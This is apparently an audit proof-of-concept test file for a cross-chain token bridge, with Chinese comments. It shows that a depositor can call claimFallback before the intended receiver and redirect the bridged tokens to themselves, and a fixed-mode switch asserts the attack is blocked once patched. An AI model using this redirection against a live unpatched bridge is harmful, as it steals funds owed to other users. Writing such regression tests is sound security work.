// P01 — 发送方通过 claimFallback 改写领取对象
// 轨道：_poc_（基线跑绿 = 违反态成立；修复态自动切换为「攻击被阻」断言）
// 前置：入金一笔并完成联邦者记账；收款人尚未领取
// 运行：hardhat test test/_poc_/P01_claim_fallback_redirect.js

const {
  BN, E18,
  deploySystem, deployToken, deposit, allowToken, federate, claimData, balanceOf, hashOf,
  CLAIMED_TOPIC, findRawLog, FIXED_MODE,
} = require('../lib/system');

contract('P01 发送方以 claimFallback 改写领取对象', (accounts) => {
  const [owner, federator, sender, receiver] = accounts;

  let bridge;
  let federation;
  let token;

  const AMOUNT = E18.mul(BN('1000'));
  const BLOCK_HASH = hashOf('origin-block-1');
  const TX_HASH = hashOf('origin-tx-1');
  const LOG_INDEX = 1;

  const cd = () => claimData({
    to: receiver,
    amount: AMOUNT,
    blockHash: BLOCK_HASH,
    transactionHash: TX_HASH,
    logIndex: LOG_INDEX,
  });

  const decodeClaimed = (receipt) => {
    const raw = findRawLog(receipt, CLAIMED_TOPIC);
    assert.ok(raw, '应产生 Claimed 事件');
    return web3.eth.abi.decodeLog(
      [
        { type: 'address', name: '_sender' },
        { type: 'uint256', name: '_amount' },
        { type: 'bytes32', name: '_blockHash' },
        { type: 'uint256', name: '_logIndex' },
        { type: 'address', name: '_reciever' },
        { type: 'address', name: '_relayer' },
        { type: 'uint256', name: '_fee' },
        { type: 'uint256', name: '_destinationChainId' },
        { type: 'uint256', name: '_originChainId' },
      ],
      raw.data,
      raw.topics.slice(1),
    );
  };

  beforeEach(async () => {
    const sys = await deploySystem({ manager: owner, federators: [federator], required: 1 });
    bridge = sys.bridge;
    federation = sys.federation;

    token = await deployToken(owner, E18.mul(BN('100000')));
    await allowToken(sys.allowTokens, token, owner);
    await token.transfer(sender, AMOUNT, { from: owner });

    await deposit(bridge, token, sender, receiver, AMOUNT);

    await federate(federation, {
      federator,
      token: token.address,
      sender,
      receiver,
      amount: AMOUNT,
      blockHash: BLOCK_HASH,
      transactionHash: TX_HASH,
      logIndex: LOG_INDEX,
    });
  });

  it('记账后桥内资产等于入金额', async () => {
    const held = await balanceOf(token, bridge.address);
    console.log('    桥内余额 =', held.toString());
    assert.equal(held.toString(), AMOUNT.toString(), '桥应持有入金的全部数量');
  });

  it(FIXED_MODE ? '修复态：fallback 不再改变赔付对象' : '发送方可在收款人之前把额度领给自己', async () => {
    const tx = await bridge.claimFallback(cd(), { from: sender });
    const decoded = decodeClaimed(tx.receipt);

    const senderBal = await balanceOf(token, sender);
    const receiverBal = await balanceOf(token, receiver);

    console.log('    入金时声明的 to   =', receiver);
    console.log('    Claimed._reciever =', decoded._reciever);
    console.log('    发送方余额 =', senderBal.toString());
    console.log('    收款人余额 =', receiverBal.toString());

    if (FIXED_MODE) {
      assert.equal(decoded._reciever.toLowerCase(), receiver.toLowerCase(), '赔付对象应保持为声明的 to');
      assert.equal(receiverBal.toString(), AMOUNT.toString(), '收款人足额收到');
      assert.equal(senderBal.toString(), '0', '发送方未获分文');
    } else {
      assert.equal(decoded._reciever.toLowerCase(), sender.toLowerCase(), '赔付对象被替换为发送方');
      assert.equal(senderBal.toString(), AMOUNT.toString(), '发送方拿回全部额度');
      assert.equal(receiverBal.toString(), '0', '收款人分文未得');
    }
  });

  it('同一笔额度不可被再次领取', async () => {
    await bridge.claimFallback(cd(), { from: sender });

    let reverted = false;
    let reason = '';
    try {
      await bridge.claim(cd(), { from: receiver });
    } catch (e) {
      reverted = true;
      reason = e.message;
    }
    console.log('    再次领取结果 =', reverted ? '回滚' : '成功');
    console.log('    回滚信息 =', reason.split('\n')[0]);
    assert.ok(reverted, '额度已被消耗，不允许二次领取');
    assert.match(reason, /Already claimed/);

    const receiverBal = await balanceOf(token, receiver);
    if (FIXED_MODE) {
      assert.equal(receiverBal.toString(), AMOUNT.toString(), '收款人已在首次领取中足额到账');
    } else {
      assert.equal(receiverBal.toString(), '0', '收款人始终未获赔付');
    }
  });
});
